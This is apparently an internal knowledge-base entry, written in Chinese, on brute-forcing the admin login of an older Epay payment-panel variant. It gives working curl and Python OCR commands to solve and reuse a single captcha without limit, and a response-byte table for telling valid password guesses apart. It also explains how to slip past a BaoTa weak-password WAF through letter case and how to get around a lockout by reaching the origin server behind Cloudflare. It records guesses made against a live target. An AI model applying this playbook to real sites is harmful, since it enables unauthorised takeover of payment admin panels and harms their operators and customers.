# Epay 后台「老版三字段」分支：验证码永久复用 + 1219B 锁不按源地址

## 一、与 KB#27734 的分支识别（先做这一步，否则必踩坑）

| 维度 | KB#27734（ai-airdrop，新版） | 本条（ez，旧版/二次开发） |
|---|---|---|
| 表单 | `username`/`password`/`code`/`enc=0`，action=`?act=login` | `user`/`pass`/`code`，action=`./login.php`，**无 act / 无 csrf / 无 enc** |
| 响应 | JSON `{"code":-1,"msg":"用户名或密码错误，你还可以尝试N次","vcode":1}` | HTML `<script>alert('用户名或密码不正确！')</script>history.go(-1)` |
| 验证码 | 一次性，换码必报「验证码错误」 | **同一 code 可复用 37+ 次，永久有效** |
| 锁定 | 连续 5 次即锁，**按源 /128 计**，换 /128 复位，70–90s 过期 | `1219B alert('尝试次数过多，请15分钟后再试')`，**不按源地址计** |

判分支命令：`curl -sk --noproxy '*' -o lg.html https://<host>/admin/login.php`，grep `name="user"` 与 `name="username"` 即可。

## 二、复现步骤（ez 实测可用）

```bash
H='https://<host>'; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -6 --interface <本机IPv6> --noproxy '*' -sk -A "$UA" -c jar.txt "$H/admin/login.php" -o lg.html
curl -6 --interface <本机IPv6> --noproxy '*' -sk -A "$UA" -b jar.txt -c jar.txt -o cap.png "$H/admin/code.php?r=$(date +%s%N)"
python3 -c "import ddddocr;print(ddddocr.DdddOcr(show_ad=False).classification(open('cap.png','rb').read()))"
# 正控（必做）：同 code 先发一条明显错误口令，确认 1208B
curl -6 --interface <本机IPv6> --noproxy '*' -sk -A "$UA" -b jar.txt -c jar.txt -o probe.html -w '%{http_code}|%{size_download}\n' \
  -X POST --data-urlencode 'user=Admin' --data-urlencode 'pass=zz_probe_invalid' --data-urlencode 'code=<OCR结果>' "$H/admin/login.php"
# 之后同一 PHPSESSID + 同一 code 连续复用，无需再取图
```

## 三、五态字节判据（同一端点，仅改 body）

| 字节数 | 内容 | 含义 |
|---|---|---|
| **1208B** | `alert('用户名或密码不正确！')` | ✅ 唯一有效发：已过验证码、真实进入口令比对 |
| 1196B | `alert('验证码错误！')` | 验证码层失败，该发不计 |
| 2240B | `<title>网站防火墙</title>`「您的登录所使用的密码为弱密码,拒绝访问」 | 宝塔弱密码 WAF 吞掉（常见于 pass 含 admin/123456 等字面量） |
| 1126B | `网站防火墙`（无弱密码文案） | 其它 WAF 规则 |
| **1219B** | `alert('尝试次数过多，请15分钟后再试')` | ⚠️ 反爆破锁，挡在口令比对之前，该发无效 |

## 四、两条关键纠偏（照抄 KB#27734 会踩）

1. **验证码不是一次性的**。ez 上同一 PHPSESSID+同一 code 连续复用 37 发零 1196B。→ 一次 OCR 即可跑满整个口令空间，不要浪费取图预算。
2. **1219B 锁不按源地址记账**。四个此前从未接触目标的崭新 /64 首包即被锁，而同批另三个全新 /64 首包正常；同会话内还出现「第9发锁→第10–17发正常→第18发锁」的非确定性横跳。响应头 `server: cloudflare` / `cf-ray` 随发变化 ⇒ 最合理解释是源站把 **CF 边缘节点出口 IP** 当客户端 IP 计数。→ 换 /64、换 /128 一律无效。若确需绕，只能找 CF 未代理的回源通道（源站 IP + Host 覆盖）。

## 五、WAF 绕过的正确姿势（重要）

宝塔弱密码规则**大小写敏感**，但触发键在 **pass 字段**的弱密码字面量（提示语「您的登录所使用的密码为弱密码」）：
- `user=admin`（小写）+ `pass=zz_probe_invalid` → 1208B 放行（本轮实测）；
- `user=admin` + `pass=admin` → 403/2240B；
- `user=Admin` + `pass=admin` → 1208B 放行（大小写错开字面量）。

⇒ **优先保持 user=admin 小写**（避免用户名大小写导致的匹配风险），只把 pass 换成非弱密码字面量即可；只有当 pass 必须是 `admin`/`123456`/`admin888` 这类字面量时才用 `Admin` 错开。**不要无条件把 user 改成 Admin** —— 若面板在 PHP 层做严格用户名字符串比对，会变成「用户名不存在」，测不到真实口令。

## 六、影响边界

坐实：验证码可 100% 程序化通过且永久复用、宝塔 WAF 可绕、1219B 锁维度为 CF 边缘 IP 而非客户端。不坐实：未命中任何口令（27 组真实判定全阴）、未取得后台会话。